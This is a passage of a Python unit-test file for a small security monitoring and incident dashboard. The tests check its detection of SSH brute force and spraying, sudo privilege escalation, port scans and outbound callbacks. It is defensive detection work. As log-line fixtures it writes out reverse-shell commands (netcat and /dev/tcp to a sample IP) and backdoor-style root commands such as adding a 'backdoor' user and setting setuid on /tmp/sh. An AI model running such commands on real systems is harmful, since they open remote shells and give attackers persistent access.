        self.assertEqual(brute_force_alerts[-1]["attempts"], 10)

    def test_ssh_password_spray_multiple_usernames_is_critical(self):
        self.reset_runtime_state()
        alerts = []

        for index, user in enumerate(("admin", "oracle", "postgres", "backup")):
            event = parse_line(
                f"2026-04-26T18:23:{index:02d}.498504+01:00 hostname sshd[36819]: "
                f"Failed password for {user} from 192.168.56.102 "
                f"port {44400 + index} ssh2"
            )
            alerts.extend(process_event(event))

        spray_alerts = [
            alert for alert in alerts
            if alert["type"] == "SSH_PASSWORD_SPRAY"
        ]

        self.assertEqual(len(spray_alerts), 1)
        self.assertEqual(spray_alerts[0]["severity"], "CRITICAL")
        self.assertEqual(spray_alerts[0]["ip"], "192.168.56.102")
        self.assertEqual(spray_alerts[0]["user"], "multiple")
        self.assertEqual(spray_alerts[0]["attempts"], 4)
        self.assertEqual(spray_alerts[0]["usernames"], ["admin", "backup", "oracle", "postgres"])

    def test_privilege_escalation_ignores_harmless_sudo_log_view(self):
        event = parse_line(
            "2026-04-26T18:30:00.000000+01:00 hostname sudo: analyst : "
            "TTY=pts/0 ; PWD=/home/analyst ; USER=root ; "
            "COMMAND=/usr/bin/tail -n 100 /var/log/auth.log"
        )

        alerts = process_event(event)

        self.assertEqual(event["event_type"], "privilege_escalation")
        self.assertNotIn("PRIVILEGE_ESCALATION", [alert["type"] for alert in alerts])

    def test_privilege_escalation_ignores_harmless_sudo_grep_audit_log(self):
        event = parse_line(
            "2026-04-26T18:30:01.000000+01:00 hostname sudo: analyst : "
            "TTY=pts/0 ; PWD=/home/analyst ; USER=root ; "
            "COMMAND=/usr/bin/grep fake@192.168.56.102 /var/log/audit/audit.log"
        )

        alerts = process_event(event)

        self.assertEqual(event["event_type"], "privilege_escalation")
        self.assertEqual(event["command"], "/usr/bin/grep fake@192.168.56.102 /var/log/audit/audit.log")
        self.assertNotIn("PRIVILEGE_ESCALATION", [alert["type"] for alert in alerts])

    def test_privilege_escalation_ignores_minisoc_operator_startup_sudo(self):
        for index, command in enumerate((
            "/usr/bin/python3 main.py",
            "/usr/bin/python3 cli.py --reset-state",
        )):
            with self.subTest(command=command):
                self.reset_runtime_state()
                event = parse_line(
                    f"2026-04-26T18:30:{10 + index:02d}.000000+01:00 hostname sudo: juan-poker : "
                    "TTY=pts/0 ; PWD=/home/juan-poker/minisoc_codex ; USER=root ; "
                    f"COMMAND={command}"
                )

                alerts = process_event(event)

                self.assertEqual(event["event_type"], "privilege_escalation")
                self.assertNotIn("PRIVILEGE_ESCALATION", [alert["type"] for alert in alerts])

    def test_privilege_escalation_ignores_minisoc_data_permission_sudo(self):
        for index, command in enumerate((
            "chown -R juan-poker:juan-poker data",
            "/usr/bin/chown -R juan-poker:juan-poker data",
        )):
            with self.subTest(command=command):
                self.reset_runtime_state()
                event = parse_line(
                    f"2026-04-26T18:30:{15 + index:02d}.000000+01:00 hostname sudo: juan-poker : "
                    "TTY=pts/0 ; PWD=/home/juan-poker/minisoc_codex ; USER=root ; "
                    f"COMMAND={command}"
                )

                alerts = process_event(event)

                self.assertEqual(event["event_type"], "privilege_escalation")
                self.assertNotIn("PRIVILEGE_ESCALATION", [alert["type"] for alert in alerts])

    def test_privilege_escalation_still_alerts_on_sudo_whoami(self):
        event = parse_line(
            "2026-04-26T18:30:02.000000+01:00 hostname sudo: analyst : "
            "TTY=pts/0 ; PWD=/home/analyst ; USER=root ; COMMAND=/usr/bin/whoami"
        )

        alerts = process_event(event)
        privilege_alerts = [
            alert for alert in alerts
            if alert["type"] == "PRIVILEGE_ESCALATION"
        ]

        self.assertEqual(event["event_type"], "privilege_escalation")
        self.assertEqual(len(privilege_alerts), 1)
        self.assertEqual(privilege_alerts[0]["user"], "analyst")
        self.assertEqual(privilege_alerts[0]["command"], "/usr/bin/whoami")

    def test_attacker_sudo_whoami_still_alerts(self):
        event = parse_line(
            "2026-04-26T18:30:20.000000+01:00 hostname sudo: socuser : "
            "TTY=pts/1 ; PWD=/home/socuser ; USER=root ; COMMAND=/usr/bin/whoami"
        )

        alerts = process_event(event)
        privilege_alerts = [
            alert for alert in alerts
            if alert["type"] == "PRIVILEGE_ESCALATION"
        ]

        self.assertEqual(len(privilege_alerts), 1)
        self.assertEqual(privilege_alerts[0]["user"], "socuser")
        self.assertEqual(privilege_alerts[0]["command"], "/usr/bin/whoami")

    def test_privilege_escalation_does_not_suppress_risky_root_commands(self):
        commands = (
            "/bin/bash",
            "/usr/bin/su root",
            "/usr/sbin/usermod -aG sudo socuser",
            "/usr/sbin/adduser backdoor",
            "/usr/bin/chmod 4755 /tmp/sh",
            "/usr/bin/chown root:root /tmp/sh",
            "/usr/bin/chown -R juan-poker:juan-poker .",
            "/usr/bin/chown -R root:root data",
            "/usr/bin/systemctl restart ssh",
        )

        for index, command in enumerate(commands):
            with self.subTest(command=command):
                self.reset_runtime_state()
                event = parse_line(
                    f"2026-04-26T18:30:{30 + index:02d}.000000+01:00 hostname sudo: analyst : "
                    "TTY=pts/0 ; PWD=/home/analyst ; USER=root ; "
                    f"COMMAND={command}"
                )

                alerts = process_event(event)
                privilege_alerts = [
                    alert for alert in alerts
                    if alert["type"] == "PRIVILEGE_ESCALATION"
                ]

                self.assertEqual(len(privilege_alerts), 1)
                self.assertEqual(privilege_alerts[0]["command"], command)

    def test_real_ufw_nmap_scan_creates_high_port_scan_incident(self):
        self.reset_runtime_state()
        alerts = []
        ports = [22, 80, 443, 445, 3389]

        for index, port in enumerate(ports):
            event = parse_line(
                f"Apr 26 09:14:2{index} ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
                "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 "
                f"PROTO=TCP SPT={45670 + index} DPT={port} SYN"
            )
            alerts.extend(process_event(event))

        port_scan_alerts = [
            alert for alert in alerts
            if alert["type"] == "PORT_SCAN"
        ]

        self.assertEqual(len(port_scan_alerts), 1)
        alert = port_scan_alerts[0]
        self.assertEqual(alert["severity"], "HIGH")
        self.assertEqual(alert["ip"], "192.168.56.102")
        self.assertEqual(alert["attempts"], 5)
        self.assertEqual(alert["unique_port_count"], 5)
        self.assertEqual(alert["ports"], ports)
        self.assertEqual(alert["observed_ports"], ports)
        self.assertEqual(alert["src_ip"], "192.168.56.102")
        self.assertEqual(alert["dst_ip"], "192.168.56.101")
        self.assertEqual(alert["scan_start"].endswith("09:14:20"), True)
        self.assertEqual(alert["scan_end"].endswith("09:14:24"), True)

        updated = incident.update_incident(
            alert,
            timeline_from_alert(alert),
            success=False,
            compromise=False,
        )

        self.assertEqual(updated["alert_type"], "PORT_SCAN")
        self.assertEqual(updated["severity"], "HIGH")
        self.assertEqual(updated["ip"], "192.168.56.102")
        self.assertEqual(updated["user"], "unknown")
        self.assertEqual(updated["attempts"], 5)
        self.assertEqual(updated["evidence"]["unique_port_count"], 5)
        self.assertEqual(updated["evidence"]["observed_ports"], ports)
        self.assertEqual(updated["evidence"]["src_ip"], "192.168.56.102")
        self.assertEqual(updated["evidence"]["dst_ip"], "192.168.56.101")

    def test_port_scan_incident_evidence_merges_later_alert_window(self):
        self.reset_runtime_state()
        first_ports = [22, 80, 443, 445, 3389]

        for index, port in enumerate(first_ports):
            event = parse_line(
                f"Apr 26 09:14:2{index} ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
                "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 "
                f"PROTO=TCP SPT={45670 + index} DPT={port} SYN"
            )
            for alert in process_event(event):
                incident.update_incident(
                    alert,
                    timeline_from_alert(alert),
                    success=False,
                    compromise=False,
                )

        later_event = parse_line(
            "Apr 26 09:14:55 ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
            "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 "
            "PROTO=TCP SPT=45699 DPT=8080 SYN"
        )
        later_alerts = process_event(later_event)

        self.assertEqual(len(later_alerts), 1)
        updated = incident.update_incident(
            later_alerts[0],
            timeline_from_alert(later_alerts[0]),
            success=False,
            compromise=False,
        )

        self.assertEqual(updated["id"], incident.list_incidents()[0]["id"])
        self.assertEqual(updated["attempts"], 6)
        self.assertEqual(updated["evidence"]["unique_port_count"], 6)
        self.assertEqual(updated["evidence"]["observed_ports"], [22, 80, 443, 445, 3389, 8080])
        self.assertEqual(updated["evidence"]["scan_start"].endswith("09:14:20"), True)
        self.assertEqual(updated["evidence"]["scan_end"].endswith("09:14:55"), True)
        self.assertEqual(updated["user"], "unknown")

    def test_port_scan_continuing_new_ports_update_same_incident_during_cooldown(self):
        self.reset_runtime_state()
        ports = [22, 80, 443, 445, 3389, 8080, 8443]
        created = None
        updated = None

        for index, port in enumerate(ports):
            event = parse_line(
                f"Apr 26 09:14:{20 + index:02d} ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
                "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 "
                f"PROTO=TCP SPT={45670 + index} DPT={port} SYN"
            )
            for alert in process_event(event):
                incident_update = incident.update_incident(
                    alert,
                    timeline_from_alert(alert),
                    success=False,
                    compromise=False,
                )
                if created is None:
                    created = incident_update
                updated = incident_update

        self.assertIsNotNone(created)
        self.assertEqual(created["id"], updated["id"])
        self.assertEqual(len(incident.list_incidents()), 1)
        self.assertEqual(updated["attempts"], 7)
        self.assertEqual(updated["severity"], "HIGH")
        self.assertEqual(updated["end"], "09:14:26")
        self.assertEqual(updated["evidence"]["unique_port_count"], 7)
        self.assertEqual(updated["evidence"]["observed_ports"], ports)
        self.assertEqual(updated["evidence"]["scan_end"].endswith("09:14:26"), True)
        self.assertEqual(updated["user"], "unknown")

    def test_port_scan_reaches_critical_at_twenty_unique_ports(self):
        self.reset_runtime_state()
        updated = None

        for index, port in enumerate(range(1, 21)):
            event = parse_line(
                f"Apr 26 09:15:{index:02d} ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
                "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 "
                f"PROTO=TCP SPT={46000 + index} DPT={port} SYN"
            )
            for alert in process_event(event):
                updated = incident.update_incident(
                    alert,
                    timeline_from_alert(alert),
                    success=False,
                    compromise=False,
                )

        self.assertIsNotNone(updated)
        self.assertEqual(len(incident.list_incidents()), 1)
        self.assertEqual(updated["severity"], "CRITICAL")
        self.assertEqual(updated["attempts"], 20)
        self.assertEqual(updated["evidence"]["unique_port_count"], 20)
        self.assertEqual(updated["evidence"]["observed_ports"], list(range(1, 21)))

    def test_port_scan_aggregates_fifty_port_rapid_ufw_scan(self):
        self.reset_runtime_state()
        updated = None

        for index, port in enumerate(range(1, 51)):
            event = parse_line(
                f"Apr 26 09:16:{index:02d} ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
                "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 "
                f"PROTO=TCP SPT={47000 + index} DPT={port} SYN"
            )
            for alert in process_event(event):
                updated = incident.update_incident(
                    alert,
                    timeline_from_alert(alert),
                    success=False,
                    compromise=False,
                )

        incidents = incident.list_incidents()
        self.assertIsNotNone(updated)
        self.assertEqual(len(incidents), 1)
        self.assertEqual(updated["id"], incidents[0]["id"])
        self.assertEqual(updated["severity"], "CRITICAL")
        self.assertEqual(updated["attempts"], 50)
        self.assertEqual(updated["end"], "09:16:49")
        self.assertEqual(updated["evidence"]["unique_port_count"], 50)
        self.assertEqual(updated["evidence"]["observed_ports"], list(range(1, 51)))
        self.assertEqual(updated["evidence"]["scan_start"].endswith("09:16:00"), True)
        self.assertEqual(updated["evidence"]["scan_end"].endswith("09:16:49"), True)

    def test_port_scan_ignores_reverse_victim_ephemeral_noise(self):
        self.reset_runtime_state()
        updated = None

        for index, port in enumerate(range(1, 51)):
            inbound_event = parse_line(
                f"Apr 26 09:17:{index:02d} ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
                "MAC=00 SRC=192.168.56.102 DST=192.168.56.101 "
                f"PROTO=TCP SPT={48000 + index} DPT={port} SYN"
            )
            for alert in process_event(inbound_event):
                updated = incident.update_incident(
                    alert,
                    timeline_from_alert(alert),
                    success=False,
                    compromise=False,
                )

            reverse_event = parse_line(
                f"Apr 26 09:17:{index:02d} ubuntu kernel: [UFW BLOCK] IN=enp0s3 OUT= "
                "MAC=00 SRC=192.168.56.101 DST=192.168.56.102 "
                f"PROTO=TCP SPT={port} DPT={50000 + index} ACK"
            )
            self.assertEqual(process_event(reverse_event), [])

        incidents = incident.list_incidents()
        self.assertIsNotNone(updated)
        self.assertEqual(len(incidents), 1)
        self.assertEqual(incidents[0]["ip"], "192.168.56.102")
        self.assertEqual(incidents[0]["user"], "unknown")
        self.assertEqual(incidents[0]["attempts"], 50)
        self.assertEqual(incidents[0]["severity"], "CRITICAL")
        self.assertEqual(incidents[0]["evidence"]["dst_ip"], "192.168.56.101")
        self.assertEqual(incidents[0]["evidence"]["observed_ports"], list(range(1, 51)))

    def test_incident_detail_renders_port_scan_evidence(self):
        alert = self.alert("PORT_SCAN", "HIGH", ip="192.168.56.102", user="unknown")
        alert.update({
            "attempts": 5,
            "unique_port_count": 5,
            "ports": [22, 80, 443, 445, 3389],
            "observed_ports": [22, 80, 443, 445, 3389],
            "src_ip": "192.168.56.102",
            "dst_ip": "192.168.56.101",
            "destination_ips": ["192.168.56.101"],
            "scan_start": "2026-04-26 09:14:20",
            "scan_end": "2026-04-26 09:14:24",
        })
        created = incident.update_incident(
            alert,
            timeline_from_alert(alert),
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Port Scan Evidence", html)
        self.assertIn("192.168.56.102", html)
        self.assertIn("192.168.56.101", html)
        self.assertIn("Unique Ports", html)
        self.assertIn("Observed Ports", html)
        self.assertIn("22, 80, 443, 445, 3389", html)
        self.assertIn("2026-04-26 09:14:20 - 2026-04-26 09:14:24", html)

    def test_incident_detail_renders_available_alert_evidence_fields(self):
        alert = self.alert(
            "SUSPICIOUS_OUTBOUND_CALLBACK",
            "HIGH",
            ip="192.0.2.10",
            user="operator",
        )
        alert.update({
            "command": "nc -e /bin/sh 198.51.100.50 4444",
            "remote_target": "198.51.100.50:4444",
            "tool": "nc",
            "src_ip": "192.0.2.10",
            "src_port": "",
            "mitre_tactic": "Command and Control",
            "mitre_technique": "T1095",
        })
        created = incident.update_incident(
            alert,
            timeline_from_alert(alert),
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            response = client.get(f"/incidents/{created['id']}")

        html = response.get_data(as_text=True)
        self.assertEqual(response.status_code, 200)
        self.assertIn("Evidence", html)
        self.assertIn("Command", html)
        self.assertIn("nc -e /bin/sh 198.51.100.50 4444", html)
        self.assertIn("Remote Target", html)
        self.assertIn("198.51.100.50:4444", html)
        self.assertIn("Tool", html)
        self.assertIn("nc", html)
        self.assertIn("Source IP", html)
        self.assertIn("192.0.2.10", html)
        self.assertIn("MITRE Tactic", html)
        self.assertIn("Command and Control", html)
        self.assertIn("MITRE Technique", html)
        self.assertIn("T1095", html)
        self.assertNotIn("Source Port", html)

    def test_suspicious_outbound_callback_rule_triggers_on_reverse_shell_command(self):
        event = parse_line(
            "2026-04-15T23:55:00 bash[1801]: operator: "
            "COMMAND=bash -i >& /dev/tcp/198.51.100.50/4444 0>&1"
        )

        alerts = process_event(event)

        self.assertEqual(len(alerts), 1)
        self.assertEqual(alerts[0]["type"], "SUSPICIOUS_OUTBOUND_CALLBACK")
        self.assertEqual(alerts[0]["severity"], "HIGH")
        self.assertEqual(alerts[0]["user"], "operator")
        self.assertEqual(alerts[0]["indicator"], "shell over /dev/tcp")
        self.assertIn("/dev/tcp/198.51.100.50/4444", alerts[0]["command"])

    def test_suspicious_outbound_callback_rule_ignores_normal_shell_command(self):
        event = parse_line(
            "2026-04-15T23:55:00 bash[1801]: operator: COMMAND=netstat -tulpn"
        )

        alerts = process_event(event)

        self.assertNotIn(
            "SUSPICIOUS_OUTBOUND_CALLBACK",
            [alert["type"] for alert in alerts],
        )

    def test_suspicious_outbound_callback_incident_flow(self):
        event = parse_line(
            "2026-04-15T23:55:00 bash[1801]: operator: "
            "COMMAND=nc -e /bin/sh 198.51.100.50 4444"
        )
        alerts = process_event(event)
        alert = alerts[0]

        updated = incident.update_incident(
            alert,
            timeline_from_alert(alert),
            success=False,
            compromise=False,
        )

        with dashboard_app.test_client() as client:
            dashboard_response = client.get("/")
            detail_response = client.get(f"/incidents/{updated['id']}")

        dashboard_html = dashboard_response.get_data(as_text=True)
        detail_html = detail_response.get_data(as_text=True)
        self.assertEqual(updated["alert_type"], "SUSPICIOUS_OUTBOUND_CALLBACK")
        self.assertEqual(updated["severity"], "HIGH")
        self.assertIn("SUSPICIOUS_OUTBOUND_CALLBACK", dashboard_html)
        self.assertIn("SUSPICIOUS_OUTBOUND_CALLBACK", detail_html)
        self.assertIn("Command and Control", detail_html)
        self.assertIn("T1095", detail_html)

    def test_direct_detection_alerts_satisfy_incident_contract(self):
        direct_alerts, _ = self.replay_contract_inputs()
        alerts_by_type = {}
        for entry in direct_alerts:
            alerts_by_type.setdefault(entry["alert"]["type"], entry)

        expected_types = {
            "DATA_EXFILTRATION_ATTEMPT",
            "INVALID_USER_SPRAY",
            "LATERAL_MOVEMENT_SSH",
            "PORT_SCAN",
            "POSSIBLE_DATA_EXFILTRATION",
            "POSSIBLE_SESSION_HIJACK",
            "PRIVILEGE_ESCALATION",
            "RECON_COMMAND_BURST",
            "REPEATED_SUDO_FAILURES",
            "SSH_BRUTE_FORCE",
            "SSH_BRUTE_FORCE_COMPROMISED",
            "SSH_PASSWORD_SPRAY",
            "SUSPICIOUS_LOGIN_NEW_IP",
            "UNUSUAL_LOGIN_TIME",
        }
        self.assertEqual(set(alerts_by_type), expected_types)

        for alert_type in sorted(expected_types):
            with self.subTest(alert_type=alert_type):
                self.assert_alert_flows_to_persisted_incident(alerts_by_type[alert_type])

    def test_correlated_alerts_satisfy_incident_contract(self):
        _, correlated_alerts = self.replay_contract_inputs()
        alerts_by_type = {
            entry["alert"]["type"]: entry
            for entry in correlated_alerts
        }

        expected_types = {
            "ACCOUNT_TAKEOVER_SUSPECTED",
            "HOST_COMPROMISE_CRITICAL",
            "MULTI_STAGE_INTRUSION",
        }
        self.assertEqual(set(alerts_by_type), expected_types)

        for alert_type in sorted(expected_types):
            with self.subTest(alert_type=alert_type):
                self.assert_alert_flows_to_persisted_incident(alerts_by_type[alert_type])

    def test_duplicate_history_entries_are_not_appended(self):
        alert = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")
        created = incident.update_incident(
            alert,
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        original_history_count = len(created["history"])

        incident.update_incident(
            alert,
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        repeated = incident.update_incident(
            alert,
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )

        self.assertEqual(len(repeated["history"]), original_history_count)

    def test_legitimate_history_updates_are_recorded(self):
        alert = self.alert("SUSPICIOUS_LOGIN_NEW_IP", "MEDIUM")
        created = incident.update_incident(
            alert,
            [{"time": "10:00:00", "event": "success_login"}],
            success=True,
            compromise=False,
        )
        original_history_count = len(created["history"])

        escalated = self.alert("HOST_COMPROMISE_CRITICAL", "CRITICAL")
        updated = incident.update_incident(
            escalated,
            [{"time": "10:01:00", "event": "privilege_escalation"}],
            success=True,
            compromise=True,
        )

        self.assertEqual(len(updated["history"]), original_history_count + 1)
        self.assertEqual(updated["history"][-1]["severity"], "CRITICAL")

    def replay_alert_types(self):
        self.reset_runtime_state()
        alert_types = []
        sample_log = Path(__file__).resolve().parents[1] / "samples" / "auth.log"

        with open(sample_log, "r") as log:
            for line in log:
                event = parse_line(line)
                if not event:
                    continue

                add_event(event)
                for alert in process_event(event):
                    alert_types.append(alert["type"])
                    alert_types.extend(
                        correlated["type"]
                        for correlated in correlation.correlate_alert(alert)
                    )

        return alert_types

    def replay_contract_inputs(self):
        self.reset_runtime_state()
        direct_alerts = []
        correlated_alerts = []
        sample_log = Path(__file__).resolve().parents[1] / "samples" / "auth.log"

        with open(sample_log, "r") as log:
            for line in log:
                event = parse_line(line)
                if not event:
                    continue

                add_event(event)
                for alert in process_event(event):
                    correlated = correlation.correlate_alert(alert)
                    direct_alerts.append(self.contract_entry(alert))
                    for correlated_alert in correlated:
                        correlated_alerts.append(self.contract_entry(correlated_alert))

        return direct_alerts, correlated_alerts

    def contract_entry(self, alert):
        timeline, success, compromise = get_timeline(alert["ip"], alert["user"])
        if "related_alerts" in alert:
            timeline = alert["timeline"]
        elif not timeline:
            timeline = timeline_from_alert(alert)

        return {
            "alert": alert,
            "timeline": timeline,
            "success": success,
            "compromise": compromise,
        }

    def assert_alert_flows_to_persisted_incident(self, entry):
        alert = entry["alert"]
        for field in ("type", "severity", "timestamp", "ip", "user", "attempts", "start", "end"):
            self.assertIn(field, alert)
            self.assertNotEqual(alert[field], "")

        self.assertIn(alert["severity"], incident.SEVERITY_RANK)
        self.assertIsInstance(entry["timeline"], list)

        alert_store.save_alert(alert)
        self.assert_latest_alert_persisted(alert)

        updated = incident.update_incident(
            alert,
            entry["timeline"],
            entry["success"],
            entry["compromise"],
        )
        self.assertTrue(updated["id"].startswith("CASE-"))
        self.assertEqual(updated["alert_type"], alert["type"])
        self.assertIn(updated["severity"], incident.SEVERITY_RANK)
        self.assertIn(updated["status"], incident.VALID_STATUSES)
        self.assertIn(updated["triage_recommendation"], incident.VALID_TRIAGE_RECOMMENDATIONS)
        self.assertIn(updated["disposition"], incident.VALID_DISPOSITIONS)
        self.assertIn(updated["resolution_reason"], incident.VALID_RESOLUTION_REASONS)
        self.assertIsInstance(updated["timeline"], list)

        loaded = incident.get_incident(updated["id"])
        self.assertIsNotNone(loaded)
        self.assertEqual(loaded["id"], updated["id"])
        self.assertEqual(loaded["alert_type"], updated["alert_type"])
        self.assertIn(loaded["triage_recommendation"], incident.VALID_TRIAGE_RECOMMENDATIONS)
        self.assertIn(loaded["disposition"], incident.VALID_DISPOSITIONS)
        self.assertIn(loaded["resolution_reason"], incident.VALID_RESOLUTION_REASONS)
        self.assertIsInstance(loaded["timeline"], list)
        self.assertIsInstance(loaded["history"], list)

    def assert_latest_alert_persisted(self, alert):
        with alert_store.connect() as connection:
            row = connection.execute(
                """
                SELECT type, severity, ip, user, payload
                FROM alerts
                ORDER BY id DESC
                LIMIT 1
                """
            ).fetchone()

        self.assertIsNotNone(row)
        self.assertEqual(row[0], alert["type"])
        self.assertEqual(row[1], alert["severity"])
        self.assertEqual(row[2], alert["ip"])
        self.assertEqual(row[3], alert["user"])
        self.assertEqual(json.loads(row[4])["type"], alert["type"])

    def alert(self, alert_type, severity, ip="203.0.113.10", user="analyst"):
        return {
            "type": alert_type,
            "severity": severity,
            "ip": ip,
            "user": user,
            "attempts": 1,
            "timeline": ["10:00:00"],
            "start": "10:00:00",
            "end": "10:00:00",
            "duration": 0,
            "timestamp": "2026-04-15 10:00:00",
        }


if __name__ == "__main__":
    unittest.main()
